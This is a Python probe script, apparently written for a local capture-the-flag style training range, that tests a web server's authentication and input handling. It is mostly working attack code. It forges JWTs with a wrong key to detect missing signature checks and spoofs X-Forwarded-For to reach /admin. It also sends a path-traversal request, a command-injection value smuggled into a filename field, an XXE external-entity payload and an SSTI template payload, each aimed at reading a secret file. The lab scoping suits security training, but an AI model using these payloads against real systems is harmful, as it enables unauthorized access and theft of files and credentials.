#!/usr/bin/env python3
"""匿名鉴权矩阵探针（ARTEX RangeServer 族，也可改路径复用到同类靶场）。

用法: python probe_auth_matrix.py [port] [secret]
  例: python probe_auth_matrix.py 8890
      python probe_auth_matrix.py 8890 range-demo-secret-do-not-reuse   # 额外跑「错误密钥/过期」变体

输出: 每行 "<tag> -> <status> <body 前 500 字>"，首行打印 /health 档位。

要点:
- 全局限流交给调用方；本脚本只发只读用例（读 DECOY 文件），不做写/删操作。
- **绝不调用 POST /__epoch、/__level 一类换盐/改档端点**（会作废同任务其他人的 flag 证据）。
- 必须 ProxyHandler({})，否则 Windows 本机代理会吃掉回环请求 → 误判端口关闭。
- 路径穿越走 http.client 原始请求行，避免 urllib 在客户端把 ../ 归一化。
- 矩阵必须含「错误密钥签名」「过期 exp」两行：只有它们能把「401」与「需正确密钥/需有效期」区分开。
"""
import json
import sys
import time
import base64
import hmac
import hashlib
import http.client
import urllib.request
import urllib.error

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8890
SECRET = (sys.argv[2] if len(sys.argv) > 2 else "").encode() or b"wrong-key-on-purpose"
HOST = "127.0.0.1"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def req(method, path, body=None, headers=None):
    h = {"Content-Type": "application/json"}
    if headers:
        h.update(headers)
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(f"http://{HOST}:{PORT}{path}", data=data, headers=h, method=method)
    try:
        with OPENER.open(r, timeout=8) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def raw_get(rawpath):
    c = http.client.HTTPConnection(HOST, PORT, timeout=8)
    c.request("GET", rawpath)          # 原始 path，不归一化
    r = c.getresponse()
    txt = r.read().decode("utf-8", "replace")
    c.close()
    return r.status, txt


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def make_token(payload, secret):
    """HS256 自签。secret 故意给错时，服务端若仍 200 即证明「签名段从不参与校验」。"""
    head = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    body = b64u(json.dumps(payload, separators=(",", ":")).encode())
    sig = b64u(hmac.new(secret, f"{head}.{body}".encode(), hashlib.sha256).digest())
    return f"{head}.{body}.{sig}"


def show(tag, pair):
    st, body = pair
    print(f"--- {tag} -> {st}")
    print(body[:500].replace("\n", " "))


show("health (记档位)", req("GET", "/health"))
show("anon / (首页声明面)", req("GET", "/"))
show("anon /api/openapi.json", req("GET", "/api/openapi.json"))
show("anon /__ledger (只读，给 sha256 指纹)", req("GET", "/__ledger"))
# 对照组: 这些应当 401/403，证明脚本没把 header 传丢
show("anon /api/orders/1 (control 401)", req("GET", "/api/orders/1"))
show("anon /api/user/profile (control 401)", req("GET", "/api/user/profile"))
show("anon /admin (control 403)", req("GET", "/admin"))
show("XFF /admin (200 = 只信 XFF 前缀/精确值，L3+ 另需 X-Forwarded-Host)",
     req("GET", "/admin", headers={"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "x"}))

# 错误密钥 + 未过期 exp：200 且 profile 带 body.flag ⇒ 验签缺失（claim 检查通过）
t_ok = make_token({"sub": "alice", "role": "admin", "tenant": "t1",
                   "exp": int(time.time()) + 7200}, SECRET)
show("wrongkey+exp /api/user/profile", req("GET", "/api/user/profile",
                                           headers={"Authorization": "Bearer " + t_ok}))
# 过期 exp：确认档位是否真的检查 exp（L3+ 才查）
t_exp = make_token({"sub": "alice", "role": "admin", "exp": int(time.time()) - 60}, SECRET)
show("expired /api/user/profile (L3+ 应 401)", req("GET", "/api/user/profile",
                                                   headers={"Authorization": "Bearer " + t_exp}))
# 真实登录 token（本族 payload 无 exp）→ 高档位会 401，属于档位行为而非口令错
st, body = req("POST", "/api/login", {"username": "alice", "password": "alice123"})
print(f"--- login -> {st} {body[:120]}")
try:
    real = json.loads(body)["token"]
    print("    login token payload:", json.loads(base64.urlsafe_b64decode(real.split('.')[1] + '==')))
    show("realtoken /api/user/profile", req("GET", "/api/user/profile",
                                            headers={"Authorization": "Bearer " + real}))
except Exception as e:
    print("    login token parse skipped:", e)

# L4+: 免鉴权路径穿越（读的是 DECOY，真凭据看 body.flag）
show("anon /media/..%2fsecret%2fflag.txt (raw)", raw_get("/media/..%2fsecret%2fflag.txt"))
# L4+: 免鉴权命令注入（只做只读的 type，cwd=FILES_ROOT）
show("anon POST /api/render/run inject",
     req("POST", "/api/render/run", {"filename": 'x.txt" & type secret\\flag.txt'}))
# L5+: XXE / SSTI（同样只读 DECOY 文件）
show("anon POST /api/import XXE",
     req("POST", "/api/import", {"xml": '<!DOCTYPE r [<!ENTITY x SYSTEM '
                                       '"file:///D:/Artex/tools/range/files/secret/flag.txt">]><r>&x;</r>'}))
show("anon POST /api/render/template SSTI",
     req("POST", "/api/render/template", {"template": "{{ open('secret/flag.txt').read() }}"}))
